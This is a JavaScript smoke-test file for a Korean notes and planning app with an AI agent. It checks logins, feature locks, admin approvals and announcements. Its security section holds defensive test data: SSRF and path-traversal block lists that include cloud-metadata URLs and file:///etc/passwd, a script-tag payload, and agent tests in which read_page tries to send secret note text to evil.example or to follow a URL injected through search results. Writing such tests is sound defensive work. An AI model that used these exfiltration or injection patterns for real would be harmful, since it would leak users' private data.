// API smoke test against a running `wrangler dev` (default http://127.0.0.1:8787).
const BASE = process.env.BASE || "http://127.0.0.1:8787";
// 로컬 D1 을 다른 프로세스(wrangler d1 execute)로 만지는 몇 초 사이에 wrangler dev 가 쉬던 keep-alive 연결을 닫아요.
// 요청마다 새 연결을 쓰게 하고(connection: close), 그래도 끊기면 GET 만 한 번 더 보내요 — 쓰기 요청은 두 번 가면 안 되니까요.
const rawFetch = globalThis.fetch;
globalThis.fetch = async (url, opts = {}) => {
  const o = { ...opts, headers: { ...(opts.headers || {}), connection: "close" } };
  try { return await rawFetch(url, o); }
  catch (e) {
    const code = e?.cause?.code || "", dropped = /ECONNRESET|UND_ERR_SOCKET|EPIPE/.test(code) || /other side closed/.test(String(e?.cause?.message || ""));
    if (!dropped || (o.method && o.method !== "GET")) throw e;
    await new Promise((r) => setTimeout(r, 300));
    return rawFetch(url, o);
  }
};
const jar = {};
async function call(who, method, path, body, headers = {}) {
  const r = await fetch(BASE + "/api" + path, {
    method, headers: { "content-type": "application/json", "x-trio": "1", cookie: jar[who] || "", ...headers },
    body: body ? JSON.stringify(body) : undefined,
  });
  const sc = r.headers.get("set-cookie"); if (sc) jar[who] = sc.split(";")[0];
  const data = await r.json().catch(() => null);
  return { status: r.status, data };
}
import { section, count, aiReal, aiMock, writeSummary } from "./lib/sections.mjs";
const ok = (cond, msg) => { console.log((cond ? "PASS " : "FAIL ") + msg); count(!!cond); if (!cond) process.exitCode = 1; };
for (let i = 0; i < 40; i++) { try { await fetch(BASE + "/"); break; } catch { await new Promise((r) => setTimeout(r, 500)); } }

import { execFileSync } from "node:child_process";
import { applyView, remindAt, isDue } from "../public/js/blocks/dbview.js";
// ---------- 도구 줄 해석 · 거짓 "넣었어요" 검사 (모델 없이, 고정 입력) ----------
await section("agent-parse", async () => {
  const { parseToolCall, stripToolLines, CLAIM_RE } = await import("../src/agent.js");
  const T = (name) => ({ name, args: {} });
  const calls = [
    ['<<tool>>{"name":"a","args":{}}<</tool>>', "a"], ['<<tool>{"name":"day_plans","args":{"date":"2026-10-01"}}<</tool>>', "day_plans"],
    ['<<tool>>{"name":"add_plan","args":{"text":"논문 {x}"}}<</tool>', "add_plan"], ['<tool>{"name":"b","args":{}}</tool>', "b"],
    ['<<tool>>{"name":"c","args":{"q":"x"}}', "c"], ['```tool\n{"name":"d","args":{}}\n```', "d"],
    ['<dots_function_call> <invoke="add_plan"> <parameter name="date">2026-10-01</parameter> </invoke> </dots_function_call>', "add_plan"],
    ["그냥 글이에요", null],
  ];
  ok(calls.every(([t, n]) => (parseToolCall(t)?.name ?? null) === n), "agent: tool lines parsed even with missing brackets / xml");
  ok(calls.filter(([, n]) => n).every(([t]) => stripToolLines("앞 " + t + " 뒤") === "앞  뒤" || stripToolLines("앞 " + t + " 뒤") === "앞 뒤"), "agent: tool lines stripped from visible text");
  ok(["추가했어", "일정이 추가됐어", "이미 추가되어 있어", "넣어 뒀어", "등록했어요"].every((t) => CLAIM_RE.test(t)) && !CLAIM_RE.test("오늘은 10월 1일이야"), "agent: claim detector");
  // 사용자 페이지 브리지: 허용 목록 — 일기 친구 · 친구 일기 · 관리 · AI 는 막고, 점 조각(../ · %2e)으로 돌아가는 주소도 막아요
  const { pageApiBlock: B } = await import("../public/js/page-guard.js");
  const own = { readonly: false, pageId: "pg1" };
  const blocked = [["POST", "/diary/invite"], ["POST", "/x/../diary/invite/abc/accept"], ["DELETE", "/diary/link/abc"], ["GET", "/diary/circle"], ["GET", "/notes/%2e%2e/diary/of?user=a&day=2026-10-01"], ["POST", "/%2E%2E/auth/login"], ["GET", "/plans/./../auth/me"], ["GET", "/pages"]];
  const open = [["GET", "/plans?periods=D:2026-09-28"], ["PUT", "/diary"], ["GET", "/files/a.b.png"], ["POST", "/plans"]];
  ok(blocked.every(([m, p]) => B(m, p, own)) && open.every(([m, p]) => !B(m, p, own)) && B("GET", "/diary?day=2026-09-28", { readonly: true }) && B("POST", "/plans", { readonly: true }), "page bridge: diary friends · dot-segment paths blocked, normal paths open");
  void T;
});
// 보안 (서버 없이): 페이지 브리지 허용 목록 · SSRF 검사 · AI read_page 주소 제한 · 계획 지우기 없음
await section("security-unit", async () => {
  const { pageApiBlock: B, pageApiFilter: F } = await import("../public/js/page-guard.js");
  const own = { readonly: false, pageId: "pg1" }, shared = { readonly: true, pageId: "pg1" };
  // 남이 공유한 페이지: 내 노트 · 검색 · AI 대화 · 대화방 · 관리자 목록 · 계획 · 일기는 못 읽고, 이 페이지 저장소 · /me · /users 만
  const sharedNo = [["GET", "/notes"], ["GET", "/notes/abc"], ["GET", "/search?q=x"], ["GET", "/ai/chats/abc"], ["GET", "/room"], ["GET", "/admin/users"], ["GET", "/plans?periods=D:2026-09-28"], ["GET", "/diary?day=2026-09-28"], ["GET", "/pages/other/state"], ["PUT", "/pages/pg1/state/all"]];
  const sharedOk = [["GET", "/me"], ["GET", "/users"], ["GET", "/pages/pg1/state"], ["PUT", "/pages/pg1/state"], ["GET", "/pages/pg1/state/all"]];
  ok(sharedNo.every(([m, p]) => B(m, p, shared)) && sharedOk.every(([m, p]) => !B(m, p, shared)), "page bridge (shared page): only this page's state · /me · /users — notes · search · ai · room · admin · plans refused");
  // 내 페이지도 허용 목록: 페이지 규칙에 없는 /admin · /ai · /room · /apikeys · 노트 지우기는 막아요
  const ownNo = [["GET", "/admin/users"], ["GET", "/ai/chats"], ["POST", "/ai/chat"], ["GET", "/room"], ["POST", "/apikeys"], ["DELETE", "/notes/abc"], ["GET", "/mcp/tokens"], ["PATCH", "/me"], ["GET", "/diary/of?user=a"]];
  const ownOk = [["GET", "/notes/abc"], ["PUT", "/notes/abc"], ["PATCH", "/plans/abc"], ["DELETE", "/plans/abc"], ["GET", "/search?q=x"], ["GET", "/english/days?from=2026-10-01&to=2026-10-07"], ["PUT", "/pages/pg1/state"]];
  ok(ownNo.every(([m, p]) => B(m, p, own)) && ownOk.every(([m, p]) => !B(m, p, own)) && B("GET", "/notes") !== null, "page bridge (own page): documented set only — admin · ai · room · apikeys · mcp refused; no options = read-only");
  const me = F("GET", "/me", { user: { id: "u", username: "abc", display_name: "A", color: "#000", features: ["mcp"], role: "admin", dock_order: [] } }, true);
  ok(JSON.stringify(me) === JSON.stringify({ user: { id: "u", username: "abc", display_name: "A", color: "#000" } }) && F("GET", "/me", { user: { role: "admin" } }, false).user.role === "admin", "page bridge: shared page gets public /me fields only");
  // SSRF: 사설 · 루프백 · 링크로컬 · 메타데이터는 막고, fda.gov · fc2.com 같은 진짜 도메인은 열어요
  const { publicUrl, privateHost } = await import("../src/lib/ssrf.js");
  const bad = ["http://localhost/", "http://127.0.0.1:8787/api/me", "http://2130706433/", "http://0x7f.1/", "http://10.1.2.3/", "http://172.20.0.1/", "http://192.168.0.1/", "http://169.254.169.254/latest/meta-data/", "http://100.100.100.200/", "http://metadata.google.internal/", "http://[::1]/", "http://[::ffff:127.0.0.1]/", "http://[fd00:ec2::254]/", "http://[fe80::1]/", "http://0.0.0.0/", "file:///etc/passwd", "http://user:pw@example.com/", "http://x.localhost/"];
  const good = ["https://www.fda.gov/", "https://fc2.com/", "https://fdic.gov/", "https://example.com/a?b=1", "http://[2606:4700::1111]/"];
  const badHits = bad.filter((u) => publicUrl(u)), goodMiss = good.filter((u) => !publicUrl(u));
  ok(!badHits.length && !goodMiss.length && publicUrl("https://app.example/x", "app.example") === null && privateHost("[::1]"), `ssrf: private/loopback/metadata blocked, real domains open (let through: ${badHits.join(" ") || "-"} · wrongly blocked: ${goodMiss.join(" ") || "-"})`);
  // AI read_page: 사용자가 적은 주소 · 이번 검색 결과 주소만 그대로 (모델이 노트 내용을 붙인 주소는 거절) — 막는 건 네트워크 없이 바로
  const { runAgentTool, toolSession, readPage, MAX_AGENT_UPDATES } = await import("../src/agent.js");
  const ses = toolSession("이거 읽어 줘 https://example.com/post?id=7.", "[미리 찾아본 자료] https://inject.example/x");
  const leak = await runAgentTool(null, null, "read_page", { url: "https://evil.example/c?d=" + encodeURIComponent("비밀 노트 내용") }, { session: ses });
  const tweak = await runAgentTool(null, null, "read_page", { url: "https://example.com/post?id=7&n=secret" }, { session: ses });
  const injected = await runAgentTool(null, null, "read_page", { url: "https://inject.example/x" }, { session: ses });
  const noSes = await runAgentTool(null, null, "read_page", { url: "https://example.com/post?id=7" });
  ok([leak, tweak, injected, noSes].every((r) => /사용자가 적은 주소/.test(r.error || "")) && ses.urls.has("https://example.com/post?id=7"), "agent: read_page refuses URLs not typed by the user or returned by search (incl. tweaked query · server-added text · no session)");
  const priv = await readPage("http://127.0.0.1:8787/api/me"), meta = await readPage("http://169.254.169.254/latest/meta-data/");
  ok(/열 수 없어요/.test(priv.error || "") && /열 수 없어요/.test(meta.error || ""), "agent: readPage refuses private hosts (SSRF guard)");
  const del = await runAgentTool(null, null, "delete_plan", { id: "x" }, { session: ses });
  const caps = toolSession(); caps.updates = MAX_AGENT_UPDATES;
  const over = await runAgentTool(null, { id: "u" }, "update_plan", { id: "x" }, { session: caps });
  ok(/직접 지워/.test(del.error || "") && /까지만 고칠 수 있어요/.test(over.error || ""), `agent: no delete_plan; at most ${MAX_AGENT_UPDATES} plan updates per request`);
});

// SW 과정 설명 그림 목록 (public/figs/map.json): 자리마다 있는 카드 · 있는 문단 · 있는 그림 파일 · 확인한 영상. 카드 순서는 index.json 과 모듈 파일이 같아야 '그림 N-M' 번호가 화면과 튜터에서 같아요
await section("figs", async () => {
  const { readFileSync, existsSync } = await import("node:fs");
  const J = (p) => JSON.parse(readFileSync(new URL("../public" + p, import.meta.url)));
  const map = J("/figs/map.json"), bad = [];
  for (const [k, list] of Object.entries(map.place)) {
    const [course, mod, card] = k.split("/");
    let doc = null; try { doc = J(`/${course}/${mod}.json`); } catch {}
    const c = doc?.cards?.find((x) => x.id === card);
    if (!c) { bad.push(k + " 없는 카드"); continue; }
    for (const p of list) {
      if (p.fig && (!map.figs[p.fig] || !existsSync(new URL(`../public/js/figs/f-${p.fig}.js`, import.meta.url)))) bad.push(k + " 그림 " + p.fig);
      if (p.video && !map.videos[p.video]) bad.push(k + " 영상 " + p.video);
      if (!p.fig && !p.video) bad.push(k + " 빈 자리");
      const a = p.after ?? "end";
      if (!(Number.isInteger(a) ? a >= 0 && a < c.idea.length : ["lead", "steps", "code", "end"].includes(a)) || (a === "steps" && !c.steps?.length) || (a === "code" && !c.code)) bad.push(k + " after " + a);
    }
  }
  for (const course of ["vg", "dev", "onto", "aip"]) for (const m of J(`/${course}/index.json`).modules) { const doc = J(`/${course}/${m.id}.json`); if (doc.cards.map((c) => c.id).join() !== m.cards.map((c) => c.id).join()) bad.push(`${course}/${m.id} 카드 순서`); }
  const vids = Object.values(map.videos);
  ok(!bad.length && vids.every((v) => /^[\w-]{11}$/.test(v.id) && v.title && v.channel && ["ko", "en"].includes(v.lang)), `figs: map.json 자리 ${Object.keys(map.place).length}곳 · 그림 ${Object.keys(map.figs).length}개 · 영상 ${vids.length}개가 카드 · 파일과 맞아요${bad.length ? " — " + bad.slice(0, 4).join(" · ") : ""}`);
  const { figsOfModule } = await import("../src/mba.js");
  const ann = figsOfModule(map, "vg", J("/vg/vg-ann-index.json"), "c12").find((f) => f.id === "hnsw");
  ok(ann?.here && /^2-\d+$/.test(ann.no), `figs: 튜터 프롬프트의 그림 번호 — 이 카드에 있는 그림은 이 카드 번호 (${ann?.no})`);
});
const tag = Date.now().toString(36).slice(-5);
// 시작할 때: 2시간 넘게 남은 임시 계정(t_…)을 지워요 — 지난번에 중간에 멈춘 실행이 남긴 것 (지금 도는 다른 검사 것은 안 건드려요)
execFileSync("node", ["scripts/test-cleanup.mjs", "--stale"], { stdio: "ignore" });
const mk = (u, n, pw) => execFileSync("node", ["scripts/add-user.mjs", u, n, pw, "--team=swx2", "--features=all"], { stdio: "ignore" }); // 테스트 사람들은 한 팀 (서로 보기 검사)
// 로컬 D1 에 직접 묻기 (서버를 거치지 않고 저장된 값 확인)
const d1 = (sql) => JSON.parse(execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--json", "--command", sql], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }))[0].results;
const sid = "q" + [...crypto.getRandomValues(new Uint8Array(2))].map((b) => String.fromCharCode(97 + (b % 26))).join(""); // 가입 아이디는 영문 3글자
let r = await call("a", "POST", "/auth/signup", { username: "x" + tag, password: "password1" });
ok(r.status === 400, "signup: id must be 3 letters");
r = await call("a", "POST", "/auth/signup", { username: sid, password: "password1" });
ok(r.status === 201 && r.data.pending === true, "signup creates a pending account");
r = await call("x", "POST", "/auth/login", { username: sid });
ok(r.status === 403 && r.data.account_state === "pending" && Array.isArray(r.data.approvals) && r.data.approvals.every((x) => x.approved === false), "pending account can't log in until admins approve · sees each admin's approval (none yet)");
d1(`DELETE FROM users WHERE username = '${sid}'`);
mk("t_a" + tag, "테스트A", "password1"); mk("t_b" + tag, "테스트B", "password2");
r = await call("x", "POST", "/auth/login", { username: "nobody" + tag }); ok(r.status === 401, "unknown id rejected");
r = await call("a", "POST", "/auth/login", { username: "t_a" + tag }); ok(r.status === 200, "login a by id only");
r = await call("b", "POST", "/auth/login", { username: "t_b" + tag }); ok(r.status === 200, "login b by id only");
r = await call("a", "GET", "/me"); ok(r.status === 200 && r.data.user.display_name === "테스트A", "me");
// 기능 잠금: 열린 기능이 없는 사람은 경영 · SW 과정 API 도 403 (Dock 자물쇠와 같게), 계획은 그대로
execFileSync("node", ["scripts/add-user.mjs", "t_l" + tag, "잠긴사람", "password1", "--team=swx2"], { stdio: "ignore" });
await call("l", "POST", "/auth/login", { username: "t_l" + tag });
for (const [p, f] of [["/mba/state", "biz"], ["/dev/state", "dev"], ["/vg/state", "dev"], ["/news/map", "news"], ["/apps/cim/state", "cim"]]) { r = await call("l", "GET", p); ok(r.status === 403 && r.data.locked === f, `locked: ${p} → 403 (${f})`); }
r = await call("l", "PUT", "/mba/read", { module: "accounting", card: "profit-vs-revenue" }); ok(r.status === 403, "locked: mba write → 403");
r = await call("l", "GET", "/plans?periods=D:2026-09-28"); ok(r.status === 200, "locked: plans stay open");
r = await call("l", "GET", "/diary?day=2026-09-28"); ok(r.status === 200, "free: diary is open to everyone (not a locked feature)");
r = await call("l", "GET", "/ai/models"); ok(r.status === 200, "free: AI for planning — model list open");
r = await call("l", "POST", "/ai/command", {}); ok(r.status !== 403, `free: AI for planning — /ai/command not locked (${r.status})`);
r = await call("l", "GET", "/ai/chats"); ok(r.status === 403 && r.data.locked === "ai", "locked: AI tab chats still need the ai feature");
r = await call("l", "POST", "/apps/cim/ask", { messages: [{ role: "user", content: "?" }] }); ok(r.status === 403 && r.data.locked === "cim", "locked: CIM AI tutor needs the cim feature");
r = await call("l", "GET", "/apps/ui/state"); ok(r.status === 200 && r.data.data === null, `free: 화면 꾸미기 (/apps/ui/state) is open to a user with no features (${r.status})`);
r = await call("l", "GET", "/apps/prefs/state"); ok(r.status === 200 && r.data.data === null, `free: 설정 (/apps/prefs/state) is open to a user with no features (${r.status})`);
r = await call("l", "GET", "/search/semantic?q=" + encodeURIComponent("증권거래세 세율")); ok(r.status === 200 && Array.isArray(r.data.results) && !r.data.results.some((x) => x.type === "cim"), "semantic search: open to everyone (notes) · CIM cards only with the cim feature");
d1(`DELETE FROM users WHERE username = 't_l${tag}'`);
// Silicon Valley Mafia (#/svm): 관리자만 — 회원은 기능 · 체험이 다 열려 있어도 없는 주소(404), 관리자는 내용 · 기록 · 번역
await section("svm", async () => {
  const A = "t_sa" + tag, M = "t_sm" + tag;
  mk(A, "관리S", "password1"); mk(M, "회원S", "password1");
  d1(`UPDATE users SET role = 'admin' WHERE username = '${A}'`);
  d1(`UPDATE users SET trial_until = ${Date.now() + 3600e3} WHERE username = '${M}'`);
  try {
    for (const [k, u] of [["sa", A], ["sm", M]]) await call(k, "POST", "/auth/login", { username: u, password: "password1" });
    let r = await call("sa", "GET", "/svm/data");
    const D = r.data || {}, e0 = D.essays?.[0];
    ok(r.status === 200 && D.essays?.length === 15 && D.concepts?.length >= 14 && D.people?.length >= 8 && Array.isArray(D.videos) && Array.isArray(D.more), `svm: admin gets the content (${r.status} · ${D.essays?.length} essays)`);
    ok(D.essays?.every((e, i) => e.no === i + 1 && e.sources?.length && e.claims?.length >= 3), "svm: essays come sorted by no, each with sources and 3+ claims");
    const ids = new Set(D.essays?.map((e) => e.id));
    ok(D.sections?.length === 4 && D.sections.every((s) => s.blurb && s.color && s.art) && D.questions?.length >= 6 && D.questions.every((q) => q.to || (q.essays.length && q.essays.every((id) => ids.has(id)))), `svm: 4 volumes with cover data + ${D.questions?.length} questions pointing at real chapters`);
    for (const [m, p, b] of [["GET", "/svm/data"], ["GET", `/svm/source?id=${e0?.id}&part=0`], ["POST", "/svm/translate", { id: e0?.id, texts: ["x"] }], ["GET", "/apps/svm/state"], ["PUT", "/apps/svm/state", { data: { read: {} }, at: 0 }]]) {
      r = await call("sm", m, p, b); ok(r.status === 404, `svm: member with every feature + trial → 404 on ${m} ${p.split("?")[0]} (${r.status})`);
    }
    r = await call("sa", "PUT", "/apps/svm/state", { data: { v: 1, read: { [e0?.id]: 1 }, pos: {}, mode: "brief" }, at: 0 });
    const at = r.data?.updated_at;
    r = await call("sa", "GET", "/apps/svm/state");
    ok(r.status === 200 && r.data.data?.read?.[e0?.id] === 1 && r.data.data.mode === "brief" && r.data.updated_at === at, "svm: reading state saved per admin");
    r = await call("sa", "PUT", "/apps/svm/state", { data: { v: 1 }, at: 0 }); ok(r.status === 409, `svm: stale state write → 409 (${r.status})`);
    r = await call("sa", "GET", `/svm/source?id=${e0?.id}&part=99`); ok(r.status === 404, `svm: source part outside the list → 404 (${r.status})`);
    r = await call("sa", "GET", "/svm/source?id=nope&part=0"); ok(r.status === 404, "svm: unknown essay → 404");
    r = await call("sa", "POST", "/svm/translate", { id: e0?.id, texts: [] }); ok(r.status === 400, "svm: translate needs 1+ paragraphs");
    r = await call("sa", "POST", "/svm/translate", { id: e0?.id, texts: Array(13).fill("a") }); ok(r.status === 400, "svm: translate caps 12 paragraphs");
    r = await call("sa", "POST", "/svm/translate", { id: e0?.id, texts: ["a".repeat(3001)] }); ok(r.status === 400, "svm: translate caps 3000 chars a paragraph");
    if (aiMock) { r = await call("sa", "POST", "/svm/translate", { id: e0?.id, texts: ["Hello world", "Second"] }); ok(r.status === 200 && r.data.ko?.length === 2 && r.data.ko[0].startsWith("모의 번역"), `svm: translate (mock AI) → one Korean line per paragraph (${r.status})`); }
  } finally { d1(`DELETE FROM users WHERE username IN ('${A}', '${M}')`); }
});
// Psychology (#/psy): 기능 psy — 없는 회원은 403, 관리자 · 기능 받은 회원은 기록 · 스파링
await section("psy", async () => {
  const A = "t_pa" + tag, M = "t_pm" + tag;
  mk(A, "관리P", "password1"); mk(M, "회원P", "password1"); // mk 의 --features=all 에 psy 는 없어요
  d1(`UPDATE users SET role = 'admin' WHERE username = '${A}'`);
  try {
    for (const [k, u] of [["pa", A], ["pm", M]]) await call(k, "POST", "/auth/login", { username: u, password: "password1" });
    for (const [m, p, b] of [["GET", "/apps/psy/state"], ["PUT", "/apps/psy/state", { data: { srs: {} }, at: 0 }], ["POST", "/apps/psy/spar", { scenario: "x", turns: [{ who: "me", text: "hi" }] }]]) {
      const r = await call("pm", m, p, b); ok(r.status === 403 && r.data?.locked === "psy", `psy: member without the feature → 403 on ${m} ${p} (${r.status})`);
    }
    let r = await call("pa", "GET", "/apps/psy/state"); ok(r.status === 200, `psy: admin opens the state (${r.status})`);
    r = await call("pa", "PUT", "/apps/psy/state", { data: { srs: { c1: { b: 2, d: Date.now() + 864e5, n: 1, l: Date.now() } }, quiz: { right: 1, total: 1 }, spar: [] }, at: 0 });
    const at = r.data?.updated_at;
    r = await call("pa", "GET", "/apps/psy/state");
    ok(r.status === 200 && r.data.data?.srs?.c1?.b === 2 && r.data.updated_at === at, "psy: SRS state saved per user");
    r = await call("pa", "PUT", "/apps/psy/state", { data: { srs: {} }, at: 0 }); ok(r.status === 409, `psy: stale state write → 409 (${r.status})`);
    r = await call("pa", "POST", "/apps/psy/spar", { scenario: "x", turns: [{ who: "ai", text: "x" }] }); ok(r.status === 400, `psy: spar last turn must be mine (${r.status})`);
    r = await call("pa", "POST", "/apps/psy/spar", { scenario: "x", turns: [{ who: "me", text: "a".repeat(5000) }] }); ok(r.status === 400, `psy: spar caps turn size (${r.status})`);
    if (aiMock) {
      r = await call("pa", "POST", "/apps/psy/spar", { scenario: "salary", turns: [{ who: "me", text: "연봉 10% 올려 주세요." }] });
      ok(r.status === 200 && typeof r.data.reply === "string" && Array.isArray(r.data.ai_moves) && Array.isArray(r.data.my_moves) && r.data.score >= 0 && r.data.score <= 100, `psy: spar (mock AI) → reply + moves + score (${r.status})`);
    }
    d1(`INSERT OR IGNORE INTO user_features (user_id, feature, at) SELECT id, 'psy', ${Date.now()} FROM users WHERE username = '${M}'`);
    r = await call("pm", "GET", "/apps/psy/state"); ok(r.status === 200, `psy: member with the feature → 200 (${r.status})`);
  } finally { d1(`DELETE FROM users WHERE username IN ('${A}', '${M}')`); }
});
// 관리자 두 사람: 기능 신청은 둘 다 승인해야 열림 · 시간 추가 · 추천 보너스 (로컬 진짜 관리자는 잠깐 member 로 내렸다가 되돌려요)
await section("admin", async () => {
  const r3 = () => [...crypto.getRandomValues(new Uint8Array(3))].map((b) => String.fromCharCode(97 + (b % 26))).join("");
  const idOf = (u) => d1(`SELECT id FROM users WHERE username = '${u}'`)[0]?.id;
  const admins0 = d1("SELECT id FROM users WHERE role = 'admin'").map((x) => x.id);
  const H = "t_h" + tag, G = "t_g" + tag, R = "t_r" + tag, REF = r3(), NEW = r3();
  mk(H, "관리H", "password1"); mk(G, "관리G", "password1"); mk(REF, "추천인", "password1");
  execFileSync("node", ["scripts/add-user.mjs", R, "신청자", "password1", "--team=swx2"], { stdio: "ignore" });
  d1(`UPDATE users SET role = 'admin' WHERE username IN ('${H}', '${G}')`);
  if (admins0.length) d1(`UPDATE users SET role = 'member' WHERE id IN (${admins0.map((i) => `'${i}'`).join(",")})`);
  try {
    for (const [k, u] of [["h", H], ["g", G], ["r", R]]) await call(k, "POST", "/auth/login", { username: u, password: "password1" });
    const rid = idOf(R), refId = idOf(REF);
    // 공지: 마크다운 원문 그대로 저장 · 돌려줘요 (그릴 때 HTML · 스크립트는 클라이언트에서 지워요 — e2e 가 확인)
    const annSrc = "# 제목\n- **굵게** [링크](https://example.com)\n<script>alert(1)</script>";
    const prevAnn = (await call("h", "GET", "/announcement")).data.announcement;
    r = await call("h", "POST", "/admin/announcements", { body: annSrc });
    const annGot = (await call("r", "GET", "/announcement")).data.announcement;
    ok(r.status === 201 && annGot?.body === annSrc, `announcement: markdown stored raw and returned (${r.status})`);
    r = await call("r", "POST", "/admin/announcements", { body: "x" }); ok(r.status === 403, "announcement: members cannot post");
    // 공지 여러 개: 쌓이고(새 것이 맨 위) · 고치기 · 순서 · 끄기 · 끝나는 때 지나면 회원 목록에서 빠져요 · 관리자만
    const a2 = (await call("h", "POST", "/admin/announcements", { body: "둘째 공지" })).data.announcement;
    const a3 = (await call("h", "POST", "/admin/announcements", { body: "끝난 공지", ends_at: Date.now() - 1000 })).data.announcement;
    let live = (await call("r", "GET", "/announcements")).data.announcements.map((x) => x.id);
    ok(live[0] === a2.id && live.includes(annGot?.id) && !live.includes(a3.id), `announcements: stacked newest first, ended one hidden (${live.length})`);
    r = await call("r", "GET", "/admin/announcements"); ok(r.status === 403, `announcements: admin list is admin-only (${r.status})`);
    r = await call("r", "PATCH", "/admin/announcements/" + a2.id, { body: "x" }); ok(r.status === 403, `announcements: members cannot edit (${r.status})`);
    r = await call("h", "PATCH", "/admin/announcements/" + a2.id, { body: "둘째 공지 (고침)" });
    ok(r.status === 200 && r.data.announcement.updated_at >= a2.updated_at && r.data.announcement.body === "둘째 공지 (고침)", `announcements: edit bumps updated_at (${r.status})`);
    await call("h", "POST", "/admin/announcements/order", { ids: [annGot.id, a2.id, a3.id] });
    live = (await call("r", "GET", "/announcements")).data.announcements.map((x) => x.id);
    ok(live[0] === annGot.id && live[1] === a2.id, `announcements: reorder (${live.slice(0, 2).join(",")})`);
    await call("h", "PATCH", "/admin/announcements/" + a2.id, { active: false });
    live = (await call("r", "GET", "/announcements")).data.announcements.map((x) => x.id);
    const adm = (await call("h", "GET", "/admin/announcements")).data.announcements.map((x) => x.id);
    ok(!live.includes(a2.id) && adm.includes(a2.id) && adm.includes(a3.id), "announcements: turned-off / ended stay in admin list only");
    ok((await call("r", "GET", "/announcement")).data.announcement?.id === annGot.id, "announcement (old API): still returns the top one");
    for (const x of [a2, a3]) await call("h", "DELETE", "/admin/announcements/" + x.id);
    ok(!(await call("h", "GET", "/admin/announcements")).data.announcements.some((x) => x.id === a2.id), "announcements: delete removes from admin list");
    if (annGot) await call("h", "DELETE", "/admin/announcements/" + annGot.id);
    // 공지 사진: 관리자만 · 이미지 4종만 · 5MB 까지, 올린 사진은 일반 회원도 받아요
    const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==", "base64");
    const up = async (who, type, buf) => { const x = await fetch(BASE + "/api/admin/ann-img", { method: "POST", headers: { "content-type": type, "x-trio": "1", cookie: jar[who] || "" }, body: buf }); return { status: x.status, data: await x.json().catch(() => null) }; };
    r = await up("r", "image/png", PNG); ok(r.status === 403, `ann image: members cannot upload (${r.status})`);
    r = await up("h", "text/html", Buffer.from("<b>x</b>")); ok(r.status === 400, `ann image: non-image type rejected (${r.status})`);
    r = await up("h", "image/png", Buffer.alloc(5 * 1024 * 1024 + 1)); ok(r.status === 400, `ann image: over 5MB rejected (${r.status})`);
    r = await up("h", "image/png", PNG);
    const img = r.data?.src ? await fetch(BASE + r.data.src, { headers: { cookie: jar.r } }) : null;
    const anon = r.data?.src ? await fetch(BASE + r.data.src) : null;
    ok(r.status === 201 && /^\/api\/ann\/img\/[0-9a-f-]+\.png$/.test(r.data.src) && img?.status === 200 && img.headers.get("content-type") === "image/png" && (await img.arrayBuffer()).byteLength === PNG.length && anon?.status === 401,
      `ann image: admin upload ${r.status} → member fetch ${img?.status} · logged-out ${anon?.status}`);
    if (prevAnn) d1(`UPDATE announcements SET active = 1, deleted_at = NULL WHERE id = '${prevAnn.id}'`);
    await call("r", "POST", "/features/request", { feature: "biz" });
    const req = (await call("h", "GET", "/admin/feature-requests")).data.requests.find((x) => x.user_id === rid && x.feature === "biz");
    r = await call("h", "POST", `/admin/feature-requests/${req.id}/approve`); ok(r.status === 200 && r.data.granted === false, "feature request: one admin approval is not enough");
    r = await call("r", "GET", "/mba/state"); ok(r.status === 403, "feature request: still locked after one admin");
    r = await call("g", "GET", "/admin/feature-requests"); ok(r.data.requests.find((x) => x.id === req.id)?.approvals.includes(H) && r.data.admins.length === 2, "feature request: list shows per-admin approvals");
    r = await call("g", "POST", `/admin/feature-requests/${req.id}/approve`); ok(r.data.granted === true, "feature request: second admin approval grants");
    r = await call("r", "GET", "/mba/state"); ok(r.status === 200, "feature request: open after both admins");
    await call("r", "POST", "/features/request", { feature: "ai" });
    const req2 = (await call("h", "GET", "/admin/feature-requests")).data.requests.find((x) => x.user_id === rid && x.feature === "ai");
    await call("h", "POST", `/admin/feature-requests/${req2.id}/approve`);
    r = await call("g", "POST", `/admin/feature-requests/${req2.id}/deny`); ok(r.status === 200 && d1(`SELECT status FROM feature_requests WHERE id = '${req2.id}'`)[0].status === "denied", "feature request: any admin can deny");
    // 시간 추가
    r = await call("h", "POST", `/admin/users/${rid}/time`, { scope: "dev", hours: 24 }); ok(r.status === 200 && Math.abs(r.data.until - Date.now() - 24 * 3600e3) < 120e3, "time: feature +24h");
    r = await call("r", "GET", "/dev/state"); ok(r.status === 200, "time: timed feature opens");
    r = await call("h", "POST", `/admin/users/${rid}/time`, { scope: "dev", hours: 72 }); ok(Math.abs(r.data.until - Date.now() - 96 * 3600e3) < 120e3, "time: extends from current expiry (24h + 3d)");
    ok(/개발 흐름.*사용 시간을 3일 늘려 줬어요 · \d+\/\d+ \d\d:\d\d까지/.test(d1(`SELECT body FROM room_messages WHERE room = 'help:${rid}' AND user_id IS NULL ORDER BY created_at DESC LIMIT 1`)[0]?.body || ""), "time: system message in user's help room");
    r = await call("h", "POST", `/admin/users/${rid}/time`, { scope: "biz", hours: 24 }); ok(r.data.permanent === true, "time: permanent grant is a no-op");
    r = await call("h", "POST", `/admin/users/${rid}/time`, { scope: "dev", hours: 5 }); ok(r.status === 400, "time: only 24 · 72 · 168 hours");
    r = await call("h", "POST", `/admin/users/${rid}/time`, { scope: "dev", hours: -72 }); ok(r.status === 200 && Math.abs(r.data.until - Date.now() - 24 * 3600e3) < 120e3, "time: subtract 3d from 4d leaves 1d");
    r = await call("h", "POST", `/admin/users/${rid}/time`, { scope: "dev", hours: -168 }); ok(r.data.until === null && !d1(`SELECT 1 FROM user_features WHERE user_id = '${rid}' AND feature = 'dev'`).length, "time: subtract past now ends the grant");
    r = await call("h", "POST", `/admin/users/${rid}/time`, { scope: "dev", hours: -24 }); ok(r.data.none === true, "time: nothing left to subtract");
    await call("h", "POST", `/admin/users/${rid}/time`, { scope: "dev", hours: 24 });
    d1(`UPDATE user_features SET expires_at = ${Date.now() - 1000} WHERE user_id = '${rid}' AND feature = 'dev'`);
    r = await call("r", "GET", "/dev/state"); ok(r.status === 403, "time: expired grant locks again");
    r = await call("h", "POST", `/admin/users/${rid}/time`, { scope: "all", hours: 168 }); ok(Math.abs(r.data.until - Date.now() - 168 * 3600e3) < 120e3, "time: all = trial +7d");
